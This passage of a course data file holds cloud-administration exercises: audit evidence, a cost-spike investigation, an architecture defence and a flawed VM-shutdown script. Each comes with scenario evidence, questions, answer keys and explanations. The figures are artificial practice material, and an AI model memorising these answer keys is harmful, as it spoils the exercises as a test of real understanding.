        answer: { e1: "ra", e2: "ds", e3: "cr", e4: "ts" },
        explanation:
          "Lesson 4: exports from the system itself beat screenshots. A screenshot that shows neither the account nor the time is weak evidence.",
      },
      {
        id: "kinds",
        kind: "table",
        lesson: 4,
        prompt: "Is each item a configuration or an activity record?",
        columns: ["Item", "Kind"],
        rows: [
          { id: "k1", label: "The list of diagnostic settings and the trail configuration", cells: [{ id: "k1", column: "Kind" }] },
          { id: "k2", label: "A sample of log entries from March", cells: [{ id: "k2", column: "Kind" }] },
          { id: "k3", label: "The current policy that restricts Regions", cells: [{ id: "k3", column: "Kind" }] },
        ],
        options: [
          { id: "config", label: "Configuration (how it is set up now)" },
          { id: "activity", label: "Activity record (what happened in the period)" },
          { id: "neither", label: "Neither: it is a provider certificate" },
        ],
        answer: { k1: "config", k2: "activity", k3: "config" },
        explanation:
          "Lesson 4: auditors often want both a configuration and an activity record over the period.",
      },
      {
        id: "rules",
        kind: "multi",
        lesson: 4,
        prompt: "Which habits make the evidence pack tidy and safe to hand over? Choose all that apply.",
        options: [
          { id: "list", label: "Work from the audit request list and answer exactly what was asked" },
          { id: "meta", label: "Record who exported each item, from which system and on what date" },
          { id: "name", label: "Name files to sort with the request list, for example AC-01-role-assignments-2026-12-17.csv" },
          { id: "redact", label: "Redact secrets, keys and customers' personal data the auditor does not need" },
          { id: "all", label: "Collect everything now and sort it later" },
          { id: "edit", label: "Store exports where anyone can edit them" },
        ],
        answer: ["list", "meta", "name", "redact"],
        explanation:
          "Lesson 4: collecting everything and sorting it later wastes time, undated evidence is weak, and exports should live in a controlled location that cannot be quietly edited.",
      },
      {
        id: "index",
        kind: "order",
        lesson: 4,
        prompt: "Put the evidence work in order.",
        items: [
          { id: "index", label: "Build the evidence index: each item, the control it supports and where the file is" },
          { id: "export", label: "Export each item with its date and source, redacting what is not needed" },
          { id: "turnon", label: "Turn on and export the missing logs, then fix the gaps found" },
          { id: "list", label: "Read the audit request list and match each line to a control and a source" },
        ],
        answer: ["list", "turnon", "export", "index"],
        explanation:
          "Lessons 3 and 4: start from the request list, close logging gaps early because logs are only evidence for the period they cover, export with who/what/when, and finish with the index.",
      },
      {
        id: "retention",
        kind: "table",
        lesson: 5,
        prompt: "Set the retention approach for each record, as the compliance lead decided.",
        columns: ["Record", "Approach"],
        rows: [
          { id: "t1", label: "Audit logs in law-audit and the audit container", cells: [{ id: "t1", column: "Approach" }] },
          { id: "t2", label: "Customer order records with personal data", cells: [{ id: "t2", column: "Approach" }] },
          { id: "t3", label: "Logs for an open legal case", cells: [{ id: "t3", column: "Approach" }] },
        ],
        options: [
          { id: "year", label: "Keep 365 days, then delete, and make them immutable during that time" },
          { id: "delete", label: "Keep no longer than necessary and set a delete date" },
          { id: "hold", label: "Apply a legal hold until the case closes" },
          { id: "forever", label: "Keep forever to be safe" },
        ],
        answer: { t1: "year", t2: "delete", t3: "hold" },
        explanation:
          "Lesson 5: retention periods come from the compliance lead, never a guess. GDPR expects personal data to be kept no longer than necessary, so set a delete date, and a legal hold keeps data beyond its normal period while a case is open.",
      },
      {
        id: "immutable",
        kind: "single",
        lesson: 5,
        prompt: "LG-02 asks that logs cannot be altered. Which setting answers it?",
        options: [
          { id: "a", label: "A time-based immutability policy of 365 days on the audit container (S3 Object Lock on AWS)." },
          { id: "b", label: "A reminder to administrators not to delete files." },
          { id: "c", label: "A shorter retention of 30 days on the workspace." },
          { id: "d", label: "A lifecycle rule that deletes logs after one day." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: immutable storage stops anyone, including administrators, from editing or deleting data during the retention period. Check the rule first: a locked policy can be extended but not shortened.",
      },
      {
        id: "workspace",
        kind: "single",
        lesson: 5,
        prompt: "The workspace law-audit keeps logs for 30 days but the audit covers a year. What is the fix?",
        options: [
          { id: "a", label: "Raise its retention to 365 days (az monitor log-analytics workspace update --retention-time 365) and check old logs can be retrieved." },
          { id: "b", label: "Leave it, because 30 days is the maximum." },
          { id: "c", label: "Copy the logs by hand each month." },
          { id: "d", label: "Rename the workspace." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: letting logs expire before the audit ends is a common mistake. A workspace can keep up to two years of interactive retention, and a retention setting nobody has tested is only a hope.",
      },
      {
        id: "review",
        kind: "single",
        lesson: 4,
        prompt: "The last access review was 14 months ago and AC-01 asks for a recent one. What do you do?",
        options: [
          { id: "a", label: "Run a new access review now, keep its record, and add it to the index." },
          { id: "b", label: "Send the 14-month-old record and say nothing about its date." },
          { id: "c", label: "Remove the request from the list." },
          { id: "d", label: "Give the auditor administrator access to find it themselves." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: evidence must be dated and recent enough to show the control worked. Gaps are fixed and recorded, not hidden.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "finops-and-cost-management",
    slug: "explain-the-cost-spike",
    ticket: {
      id: "INC-3055",
      title: "Explain the Cost Spike",
      priority: "High",
      from: "Sofia Patel, Cloud Finance Lead",
      request:
        "The cloud bill is double last month's. Work out what happened, who owns it, and set things up so a spike like this cannot surprise us again.",
      requirements: [
        "Find the biggest changes",
        "Name the owners",
        "Create a budget with alerts",
        "Recommend actions",
        "Complete all parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Sofia's message",
        kind: "email",
        body:
          "Subject: November bill\n\nHi,\nOctober was about 4,000 and November is on course for about 8,200. Nobody has told me why. I looked at the chart today and the last day looks tiny, so I assume the bill is falling again. Finance wants a one-page explanation by Friday and a way to stop it recurring. I would also like each team to see its own costs.\nThanks, Sofia",
      },
      {
        id: "byservice",
        title: "Cost by service (monthly)",
        kind: "table",
        body:
          "Service | October | November\nVirtual machines | 1,500 | 1,560\nStorage | 700 | 720\nLog Analytics | 400 | 2,950\nData transfer out | 150 | 1,700\nDatabases | 900 | 950\nOther | 350 | 320\nTotal | 4,000 | 8,200",
      },
      {
        id: "daily",
        title: "Log Analytics daily cost, grouped by resource",
        kind: "table",
        body:
          "Resource | 1 to 11 Nov (per day) | From 12 Nov (per day)\nlaw-shop-prod | 13 | 14\nlaw-debug-orders | 0 | 190\n\nData transfer out, daily: roughly 5 until 8 Nov, then about 110 a day from 9 Nov. The resource is stshare-exports (a storage account), tagged owner=data-team, cost-center=2210.",
      },
      {
        id: "activity",
        title: "Activity log extract",
        kind: "log",
        body:
          "2026-11-09 16:42 | tom.baker@contoso.example | Update storage account stshare-exports | public network access enabled; container 'exports' set to anonymous blob access\n2026-11-12 09:05 | amira.khan@contoso.example | Create Log Analytics workspace law-debug-orders | tags: (none)\n2026-11-12 09:20 | amira.khan@contoso.example | Update diagnostic settings on app-orders-prod | verbose logs sent to law-debug-orders\n\nNote: the cost data for the most recent day is still arriving.",
      },
      {
        id: "tags",
        title: "Tag coverage this month",
        kind: "table",
        body:
          "Cost-center tag | Share of November cost\n1042 (web team) | 38%\n2210 (data team) | 27%\nNo cost-center tag | 35%\n\nThe resource group tags are not on the resources inside them. Two teams use the spellings CostCentre and cost-center.",
      },
    ],
    parts: [
      {
        id: "scope",
        kind: "single",
        lesson: 1,
        prompt: "Before reading the chart, what should you check first?",
        options: [
          { id: "a", label: "That the scope, date range and granularity are the right ones, so you are not looking at one subscription out of several." },
          { id: "b", label: "Only the grand total, because grouping hides the truth." },
          { id: "c", label: "That the forecast is switched off." },
          { id: "d", label: "The cheapest service first." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: choose the right scope, date range, granularity and group-by before you read the chart. Looking at one subscription out of five, or only at the total, are common mistakes.",
      },
      {
        id: "lastday",
        kind: "single",
        lesson: 1,
        prompt: "Sofia thinks the bill is falling because the last day looks tiny. What do you tell her?",
        options: [
          { id: "a", label: "Usage data usually appears hours after the resource ran, so the most recent day is incomplete. Judge by complete days." },
          { id: "b", label: "She is right: costs fall at the end of the month." },
          { id: "c", label: "The tool is broken and the bill cannot be trusted." },
          { id: "d", label: "The forecast is always wrong." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: costs are not instant, so today's chart is incomplete. Judging by the current day is a common mistake, and the report should say that data is still arriving.",
      },
      {
        id: "grow",
        kind: "table",
        lesson: 5,
        prompt: "Work from the top down using the cost-by-service table. Which services explain the change?",
        columns: ["Service", "Role in the increase"],
        rows: [
          { id: "g1", label: "Log Analytics (400 to 2,950)", cells: [{ id: "g1", column: "Role in the increase" }] },
          { id: "g2", label: "Data transfer out (150 to 1,700)", cells: [{ id: "g2", column: "Role in the increase" }] },
          { id: "g3", label: "Virtual machines (1,500 to 1,560)", cells: [{ id: "g3", column: "Role in the increase" }] },
        ],
        options: [
          { id: "main", label: "Main cause" },
          { id: "other", label: "Second cause" },
          { id: "normal", label: "Ordinary growth, not the cause" },
        ],
        answer: { g1: "main", g2: "other", g3: "normal" },
        explanation:
          "Lesson 5: confirm the period, find the services that grew, then narrow down. About 2,550 of the 4,200 increase is Log Analytics and about 1,550 is data transfer out. The biggest service is not the one that changed.",
      },
      {
        id: "logcause",
        kind: "single",
        lesson: 5,
        prompt: "Which resource and change explains the Log Analytics increase?",
        options: [
          { id: "a", label: "law-debug-orders, created on 12 November and fed verbose logs by app-orders-prod." },
          { id: "b", label: "law-shop-prod, whose daily cost barely moved." },
          { id: "c", label: "The virtual machines." },
          { id: "d", label: "A price rise by the provider." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: group by resource, find the day the cost stepped up and link it to a change in the activity log. Here the step from 0 to about 190 a day starts the day the workspace appeared and verbose diagnostics were switched on.",
      },
      {
        id: "transfercause",
        kind: "single",
        lesson: 5,
        prompt: "Which change explains the jump in data transfer out from 9 November?",
        options: [
          { id: "a", label: "stshare-exports was opened to the public network and its container set to anonymous access on 9 November. Its owner must be told at once." },
          { id: "b", label: "A free allowance reset on the 9th." },
          { id: "c", label: "The December price list." },
          { id: "d", label: "The orders app being deleted." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: link the finding to the activity log. Public access and a spike in outbound data may be a cost problem and a security problem, so tell the owner and the security team before changing anything.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 5,
        prompt: "Put the investigation in order.",
        items: [
          { id: "report", label: "Write the finding: what grew, by how much, why, who owns it and the recommended action" },
          { id: "log", label: "Check the activity log for what changed on the day it stepped up" },
          { id: "service", label: "Confirm the period, then find which service grew" },
          { id: "resource", label: "Narrow to the resource group, then the resource, and compare with the same days last month" },
        ],
        answer: ["service", "resource", "log", "report"],
        explanation:
          "Lesson 5: work from the top down, link the change to the activity log, and report plainly with the owner and the action.",
      },
      {
        id: "action",
        kind: "table",
        lesson: 5,
        prompt: "Choose the recommended action for each finding.",
        columns: ["Finding", "Action"],
        rows: [
          { id: "a1", label: "law-debug-orders: a debugging workspace nobody has tagged", cells: [{ id: "a1", column: "Action" }] },
          { id: "a2", label: "stshare-exports: public and expensive, owned by the data team", cells: [{ id: "a2", column: "Action" }] },
          { id: "a3", label: "Virtual machines: small normal growth", cells: [{ id: "a3", column: "Action" }] },
        ],
        options: [
          { id: "ask", label: "Find the owner (Amira), confirm the debugging is finished, then reduce the logging or delete the workspace" },
          { id: "escalate", label: "Tell the data team and security first, then close the public access if it is not needed" },
          { id: "accept", label: "Accept it and keep watching" },
          { id: "delete", label: "Delete it immediately without asking" },
        ],
        answer: { a1: "ask", a2: "escalate", a3: "accept" },
        explanation:
          "Lesson 5: deleting a resource before finding out who owns it is a common mistake. Work out the owner, confirm the cause and then resize, delete, schedule or accept.",
      },
      {
        id: "tagcover",
        kind: "single",
        lesson: 3,
        prompt: "35% of the cost has no cost-center tag. What does that mean for the report?",
        options: [
          { id: "a", label: "Over a third of the cost cannot be assigned to anyone. Fix tagging before relying on per-team numbers." },
          { id: "b", label: "Nothing: untagged cost belongs to finance." },
          { id: "c", label: "The tag filter is broken." },
          { id: "d", label: "The tags will be applied to past costs automatically." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: tagging is only useful when it is complete, and tags added later do not relabel past costs. Report the untagged share every month; making it visible shrinks it.",
      },
      {
        id: "tagfix",
        kind: "multi",
        lesson: 3,
        prompt: "Which changes will improve tagging? Choose all that apply.",
        options: [
          { id: "names", label: "Agree one spelling, such as CostCenter, instead of CostCentre and cost-center" },
          { id: "policy", label: "Use Azure Policy to require an owner or cost-center tag at creation" },
          { id: "inherit", label: "Turn on tag inheritance in Cost Management, because resource group tags are not copied to resources" },
          { id: "merge", label: "Add tags with az tag update --operation merge so existing tags are kept" },
          { id: "names2", label: "Use each person's name as the tag value, so it is obvious who to blame" },
        ],
        answer: ["names", "policy", "inherit", "merge"],
        explanation:
          "Lesson 3: inconsistent spellings become separate groups, a policy at creation is easier than chasing tags, resource group tags do not reach the resources, and personal names go stale when people move.",
      },
      {
        id: "awstag",
        kind: "single",
        lesson: 3,
        prompt: "The company also tags its AWS instances with CostCenter but the tag is missing from Cost Explorer. What is missing?",
        options: [
          { id: "a", label: "The tag must be activated as a cost allocation tag in the Billing console, and may take up to a day to appear." },
          { id: "b", label: "Nothing: AWS tags never appear in cost reports." },
          { id: "c", label: "The tag needs to be renamed in lowercase." },
          { id: "d", label: "Past costs are re-labelled once a month." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: in AWS a tag must be activated as a cost allocation tag before it appears in cost reports, and it does not relabel past costs.",
      },
      {
        id: "budget",
        kind: "multi",
        lesson: 2,
        prompt: "How should the new budgets be set up? Choose all that apply.",
        options: [
          { id: "thresholds", label: "Alerts at several thresholds such as 50, 80 and 100 percent" },
          { id: "forecast", label: "A forecasted alert at 100 percent, so the warning comes before the money is spent" },
          { id: "team", label: "A tighter budget for each team or project, as well as one for the subscription" },
          { id: "recipients", label: "Recipients that are a shared mailbox or group, tested so a mistyped address does not defeat the alert" },
          { id: "stop", label: "Rely on the budget to switch resources off when it is reached" },
        ],
        answer: ["thresholds", "forecast", "team", "recipients"],
        explanation:
          "Lesson 2: a budget warns by default and does not stop spending. Alerting only at 100 percent of actual spend is too late, one big budget makes nobody responsible, and an alert nobody reads is the same as no alert.",
      },
      {
        id: "budgetstop",
        kind: "single",
        lesson: 2,
        prompt: "The budget is exceeded at 3 a.m. and nothing stops. A manager asks why. What is true?",
        options: [
          { id: "a", label: "A budget only warns by default, and cost data lags, so the alert can arrive hours late. Stopping resources needs a budget action or an automation behind an action group." },
          { id: "b", label: "Budgets always switch off the most expensive resource." },
          { id: "c", label: "Budgets run in real time." },
          { id: "d", label: "The budget was deleted automatically." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: a budget is a safety net, not a real-time brake. AWS Budgets actions or an Azure action group runbook can respond automatically when a threshold is crossed.",
      },
      {
        id: "anomaly",
        kind: "single",
        lesson: 5,
        prompt: "What would have caught the November spike in days instead of weeks?",
        options: [
          { id: "a", label: "Cost anomaly detection alerts (Azure anomaly alerts, AWS Cost Anomaly Detection) sent to a team that reads them." },
          { id: "b", label: "Waiting for the invoice." },
          { id: "c", label: "A yearly review." },
          { id: "d", label: "Turning off cost data." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: anomaly detection watches for spending that departs from the usual pattern. Fixing the spike but setting no alert for next time is a common mistake.",
      },
      {
        id: "showback",
        kind: "table",
        lesson: 4,
        prompt: "Sofia wants each team to see its own costs. Match the terms.",
        columns: ["Term", "Meaning"],
        rows: [
          { id: "s1", label: "Showback", cells: [{ id: "s1", column: "Meaning" }] },
          { id: "s2", label: "Chargeback", cells: [{ id: "s2", column: "Meaning" }] },
          { id: "s3", label: "Cost allocation rule", cells: [{ id: "s3", column: "Meaning" }] },
        ],
        options: [
          { id: "show", label: "Reports each team's cost to them without moving money" },
          { id: "charge", label: "Bills the cost to the team's own budget" },
          { id: "rule", label: "Splits shared costs between owners by an agreed rule" },
          { id: "tag", label: "A name and value pair on a resource" },
        ],
        answer: { s1: "show", s2: "charge", s3: "rule" },
        explanation:
          "Lesson 4: showback creates awareness, chargeback moves cost into team budgets, and allocation rules or AWS Cost Categories divide shared costs.",
      },
      {
        id: "start",
        kind: "single",
        lesson: 4,
        prompt: "With 35% of costs untagged, which model should the company start with?",
        options: [
          { id: "a", label: "Showback, with a written shared-cost rule agreed with finance and the team leads." },
          { id: "b", label: "Chargeback straight away, so teams feel it." },
          { id: "c", label: "Neither, until every cost is perfect." },
          { id: "d", label: "Chargeback for the data team only, as a punishment." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: showback is the usual starting point. Starting chargeback before the tags are reliable means arguing about every number, and showback should be information, not blame.",
      },
      {
        id: "report",
        kind: "multi",
        lesson: 4,
        prompt: "What should each team's monthly report contain? Choose all that apply.",
        options: [
          { id: "total", label: "Total cost and the change from last month" },
          { id: "top", label: "The top three services" },
          { id: "untagged", label: "The untagged remainder" },
          { id: "sched", label: "Delivery to the team on a schedule" },
          { id: "blame", label: "A list of the people to blame" },
        ],
        answer: ["total", "top", "untagged", "sched"],
        explanation:
          "Lesson 4: one monthly report per team with the total, the change, the top services and the untagged remainder, sent to the people who can change the spending. Treating showback as blame defeats its purpose.",
      },
      {
        id: "finops",
        kind: "table",
        lesson: 6,
        prompt: "Place each activity in the FinOps lifecycle stage it belongs to.",
        columns: ["Activity", "Stage"],
        rows: [
          { id: "f1", label: "Tagging and showback reports", cells: [{ id: "f1", column: "Stage" }] },
          { id: "f2", label: "Rightsizing and commitment discounts", cells: [{ id: "f2", column: "Stage" }] },
          { id: "f3", label: "Budgets with named owners and a monthly review", cells: [{ id: "f3", column: "Stage" }] },
        ],
        options: [
          { id: "inform", label: "Inform" },
          { id: "optimize", label: "Optimize" },
          { id: "operate", label: "Operate" },
        ],
        answer: { f1: "inform", f2: "optimize", f3: "operate" },
        explanation:
          "Lesson 6: Inform shows who spends what, Optimize acts on it and Operate makes the loop routine. Allocation comes before optimization, and the framework names have been revised, so cite the current version.",
      },
      {
        id: "focus",
        kind: "single",
        lesson: 6,
        prompt: "The company will add AWS costs to the same report. What does FOCUS give you?",
        options: [
          { id: "a", label: "A common set of columns and meanings for cost data, such as BilledCost, EffectiveCost and ServiceName, so one query can cover both clouds. It does not make the services identical." },
          { id: "b", label: "Automatic removal of all cost differences between providers." },
          { id: "c", label: "Discounts from every provider." },
          { id: "d", label: "A replacement for tags." },
        ],
        answer: "a",
        explanation:
          "Lesson 6: FOCUS standardizes the columns, not the services or how each provider discounts. Filter on ChargeCategory before comparing BilledCost across months, so a one-off purchase is not mistaken for usage.",
      },
      {
        id: "cli",
        kind: "single",
        lesson: 1,
        prompt: "Which command shows November's AWS cost by service, as a monthly total?",
        options: [
          { id: "a", label: "aws ce get-cost-and-usage --time-period Start=2026-11-01,End=2026-12-01 --granularity MONTHLY --metrics UnblendedCost --group-by Type=DIMENSION,Key=SERVICE" },
          { id: "b", label: "aws ce get-cost-and-usage --time-period Start=2026-11-01,End=2026-11-30 --granularity MONTHLY --group-by Type=DIMENSION,Key=SERVICE" },
          { id: "c", label: "aws budgets create-budget --account-id 111122223333" },
          { id: "d", label: "aws ec2 create-tags --resources i-0abc1234567890def" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: the end date is exclusive, so End=2026-12-01 covers all of November, and the call needs the metric as well as the grouping.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "capstone-design-and-defend-an-architecture",
    slug: "design-and-defend-the-platform",
    ticket: {
      id: "REQ-3062",
      title: "Design and Defend the Platform",
      priority: "High",
      from: "Hannah Brooks, Operations Director",
      request:
        "The board meets in two weeks to approve the move of Contoso Retail's web shop and stock system to Azure before the data centre lease ends. I need you to turn our requirements into a design, put numbers and risks on it, and be ready to defend it. Please work through the evidence and make the calls.",
      requirements: [
        "Work from measurable requirements.",
        "Record decisions with alternatives.",
        "Choose a disaster recovery option from the evidence.",
        "Present cost as a range and rank risks.",
        "Complete all ten parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "brief",
        title: "Hannah's brief",
        kind: "email",
        body:
          "Subject: Board approval for the platform\n\nHi,\nWe are a retailer with 600 staff, a web shop used by customers across Europe, and a stock system. We have 4 TB of data, a six-person IT team and about 25,000 euros a month to spend. Card payments go through a third party. The data centre lease ends in 12 months. Checkout must be available 99.9% of the month and must recover within an hour with at most 15 minutes of order data lost. I think sales days could reach 700 orders a minute but nobody has confirmed it.\nThanks, Hannah",
      },
      {
        id: "recovery",
        title: "Disaster recovery options for the order system (practice figures)",
        kind: "table",
        body:
          "Option | Expected extra cost per month (EUR) | Recovery time we tested or expect | Meets the 1 hour recovery target\nBackup and restore | about 200 | about 10 hours | No\nWarm standby in North Europe | about 700 | 38 minutes in the last game day | Yes\nActive-active in two regions | about 2,100 | a few minutes | Yes",
      },
      {
        id: "estimate",
        title: "Cost estimate in progress (illustrative practice figures)",
        kind: "table",
        body:
          "Item | Monthly (EUR, expected)\nWeb tier, three zones | about 800\nAzure SQL, zone redundant | about 1,400\nAzure Firewall Standard and data | about 1,100\nFront Door and WAF | about 450\nBackup and DR replication | about 700\nLog Analytics, 60 GB per day | about 4,600\nSupport plan | about 100\nEstimate date and region: December 2026, West Europe. Confirm every line in the pricing calculator.",
      },
      {
        id: "risks",
        title: "Draft risk list (likelihood and impact scored 1 to 5)",
        kind: "table",
        body:
          "ID | Risk | Likelihood | Impact\nR1 | Single region outage | 2 | 5\nR2 | Leaked automation credential | 3 | 4\nR3 | Log costs overrun the budget | 4 | 4\nR4 | Migration misses the lease end | 3 | 5",
      },
    ],
    parts: [
      {
        id: "measurable",
        kind: "single",
        lesson: 1,
        prompt: "Which of these is a measurable requirement the design can be tested against?",
        options: [
          { id: "a", label: "Checkout is available 99.9% of the month, recovers within 1 hour and loses at most 15 minutes of orders" },
          { id: "b", label: "The shop must be highly available" },
          { id: "c", label: "The system should be fast and secure" },
          { id: "d", label: "We want best-practice architecture" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: requirements must be measurable, such as an availability target plus an RTO and an RPO. \"Highly available\" cannot be tested.",
      },
      {
        id: "classify",
        kind: "table",
        lesson: 1,
        prompt: "Classify each statement from Hannah's brief.",
        columns: ["Kind"],
        rows: [
          { id: "orders", label: "Customers can place orders", cells: [{ id: "orders-c", column: "Kind" }] },
          { id: "sla", label: "Checkout is available 99.9% of the month", cells: [{ id: "sla-c", column: "Kind" }] },
          { id: "lease", label: "The data centre lease ends in 12 months", cells: [{ id: "lease-c", column: "Kind" }] },
          { id: "peak", label: "Sales days could reach 700 orders a minute (not confirmed)", cells: [{ id: "peak-c", column: "Kind" }] },
        ],
        options: [
          { id: "functional", label: "Functional requirement" },
          { id: "nonfunctional", label: "Non-functional requirement" },
          { id: "constraint", label: "Constraint" },
          { id: "assumption", label: "Assumption" },
        ],
        answer: { "orders-c": "functional", "sla-c": "nonfunctional", "lease-c": "constraint", "peak-c": "assumption" },
        explanation:
          "Lesson 1: functional requirements say what the system does, non-functional ones say how well, constraints are limits you did not choose, and assumptions are believed but unconfirmed, so each needs an owner to confirm it.",
      },
      {
        id: "adr-order",
        kind: "order",
        lesson: 2,
        prompt: "Put the parts of an architecture decision record for the network design in order.",
        items: [
          { id: "decision", label: "Decision: hub-and-spoke with a firewall in the hub" },
          { id: "title", label: "Title: ADR-004 Use a hub-and-spoke network" },
          { id: "consequences", label: "Consequences: what gets easier, what gets harder, new risks" },
          { id: "context", label: "Context: the requirements and forces behind the decision" },
          { id: "status", label: "Status: accepted" },
          { id: "options", label: "Options considered and why each was rejected" },
        ],
        answer: ["title", "status", "context", "options", "decision", "consequences"],
        explanation:
          "Lesson 2: an ADR has a title, a status, the context, the options considered, the decision and the consequences, each tied back to a requirement.",
      },
      {
        id: "supersede",
        kind: "single",
        lesson: 2,
        prompt: "Six months later the team changes the firewall decision. What should happen to ADR-004?",
        options: [
          { id: "a", label: "Write a new ADR and mark ADR-004 as superseded by it, so the reasoning trail stays visible" },
          { id: "b", label: "Edit ADR-004 to show the new decision" },
          { id: "c", label: "Delete ADR-004" },
          { id: "d", label: "Leave it unchanged and record nothing" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: ADRs are immutable history. A changed decision gets a new ADR and the old one is marked superseded.",
      },
      {
        id: "diagram",
        kind: "multi",
        lesson: 3,
        prompt: "The security reviewer will check the network diagram. Which items belong on it? Choose all that apply.",
        options: [
          { id: "a", label: "Real names and address ranges, such as the hub 10.0.0.0/16" },
          { id: "b", label: "Arrows with direction and port, such as HTTPS 443" },
          { id: "c", label: "Trust boundaries and the recovery path" },
          { id: "d", label: "The local administrator password of each server" },
          { id: "e", label: "Unlabelled boxes so the picture looks tidy" },
        ],
        answer: ["a", "b", "c"],
        explanation:
          "Lesson 3: label real names and numbers, show data flows with direction and protocol, and show trust boundaries and the recovery path. A diagram of unlabelled boxes cannot be reviewed, and credentials never belong on one.",
      },
      {
        id: "dr-choice",
        kind: "single",
        lesson: 4,
        prompt: "Using the recovery table and the 1 hour target, which option should you recommend, and why?",
        options: [
          { id: "a", label: "Warm standby: it meets the target (38 minutes tested) for about 700 euros a month, where active-active costs about three times as much" },
          { id: "b", label: "Backup and restore: it is the cheapest, and 10 hours is close enough to 1 hour" },
          { id: "c", label: "Active-active: always choose the most expensive option" },
          { id: "d", label: "No disaster recovery: the cloud never fails" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: link each disaster recovery option to the RTO and RPO it can meet. Backup and restore is cheapest and slowest and misses the target. Warm standby meets it, and the extra cost of active-active is not justified by this requirement.",
      },
      {
        id: "range",
        kind: "single",
        lesson: 4,
        prompt: "How should the cost estimate for the board be presented?",
        options: [
          { id: "a", label: "As a range (low, expected, high) with the drivers of each, the date and the region, built from the pricing calculator" },
          { id: "b", label: "As one exact number, to show confidence" },
          { id: "c", label: "As the compute cost only, because the rest is small" },
          { id: "d", label: "Without the logging and backup lines, to look cheaper" },
        ],
        answer: "a",
        explanation:
          "Lesson 4: give a range, not a single number, note the date and region, and include hidden costs such as logs, backup and replication. In this estimate Log Analytics is the biggest line and deserves attention.",
      },
      {
        id: "risk-rank",
        kind: "order",
        lesson: 4,
        prompt: "Score each risk as likelihood multiplied by impact and rank them, highest score first.",
        items: [
          { id: "r1", label: "R1 Single region outage" },
          { id: "r4", label: "R4 Migration misses the lease end" },
          { id: "r2", label: "R2 Leaked automation credential" },
          { id: "r3", label: "R3 Log costs overrun the budget" },
        ],
        answer: ["r3", "r4", "r2", "r1"],
        explanation:
          "Lesson 4: score likelihood and impact from 1 to 5 and multiply. R3 is 4 x 4 = 16, R4 is 3 x 5 = 15, R2 is 3 x 4 = 12 and R1 is 2 x 5 = 10. Every risk then needs a response and an owner.",
      },
      {
        id: "lead",
        kind: "single",
        lesson: 5,
        prompt: "Which opening best presents the disaster recovery recommendation to the board?",
        options: [
          { id: "a", label: "\"We recommend a warm standby in North Europe. It meets the one-hour recovery target for about 700 euros a month.\"" },
          { id: "b", label: "\"First, let me walk through every box on the diagram, starting at the left.\"" },
          { id: "c", label: "\"There are no risks with this design.\"" },
          { id: "d", label: "\"It should probably work.\"" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: lead with the decision, then the reason, linked to evidence such as the requirement, the cost and the game day result. Claiming no risks, or walking through every box, loses the audience.",
      },
      {
        id: "unknown-question",
        kind: "single",
        lesson: 5,
        prompt: "The finance director asks what happens to the cost if sales days become monthly, and you do not know. What do you do?",
        options: [
          { id: "a", label: "Say you do not know, restate the question, and promise a time to come back with the answer from the calculator" },
          { id: "b", label: "Give a confident number to avoid looking unprepared" },
          { id: "c", label: "Argue that the question is not relevant" },
          { id: "d", label: "End the meeting without a decision or owner" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: do not bluff. Say you will find out and by when, and finish with a clear decision, owner and next step.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "scripting-and-automation-with-cli-and-powershell",
    slug: "stop-dev-vms-every-evening",
    ticket: {
      id: "REQ-3047",
      title: "Stop Dev VMs Every Evening",
      priority: "Normal",
      from: "Sofia Patel, Cloud Finance Lead",
      request:
        "Dev VMs cost us money overnight and weekends. Can they shut down by themselves? Review the draft script and the test results, and tell me how it should be fixed, scheduled and tested before it touches anything real.",
      requirements: [
        "Use the evidence on this page: Sofia's note, the VM inventory, the draft script and the test run.",
        "Complete all six parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Sofia's note",
        kind: "email",
        body:
          "Subject: Dev VMs all night\n\nHi,\nOur developers leave their VMs running all night and at weekends and we pay for it. Anything tagged environment=dev should be off by 19:00 on weekdays. Production must never be touched. A colleague started a script but I do not trust it yet, and I want to know it will not fail quietly.\nThanks, Sofia",
      },
      {
        id: "inventory",
        title: "VM inventory (subscription Contoso-Dev)",
        kind: "table",
        body:
          "Name | Tag environment | Power state\nvm-dev-api | dev | VM running\nvm-dev-web | dev | VM running\nvm-dev-old | dev | VM deallocated\nvm-test-db | Dev | VM running\nvm-prod-web | prod | VM running\nvm-lab-01 | (no tags) | VM running",
      },
      {
        id: "script",
        title: "Draft script from a colleague",
        kind: "note",
        body:
          "$vms = Get-AzVM -Status\n\nforeach ($vm in $vms) {\n    Stop-AzVM -Name $vm.Name -ResourceGroupName $vm.ResourceGroupName -Force\n}\n\nWrite-Output \"Done\"",
      },
      {
        id: "testrun",
        title: "Test run on a laptop",
        kind: "log",
        body:
          "PS> .\\Stop-DevVms.ps1\nStopping... vm-dev-api\nStopping... vm-dev-web\nStopping... vm-dev-old\nStopping... vm-test-db\nStopping... vm-prod-web\nStopping... vm-lab-01\nDone\n\nThe test was run while signed in as a subscription Owner, and the subscription selected was whichever one was used last.",
      },
    ],
    parts: [
      {
        id: "problems",
        kind: "multi",
        lesson: 2,
        prompt: "What is wrong with the draft script? Choose all that apply.",
        options: [
          { id: "nofilter", label: "It has no tag filter, so it stops every VM including vm-prod-web." },
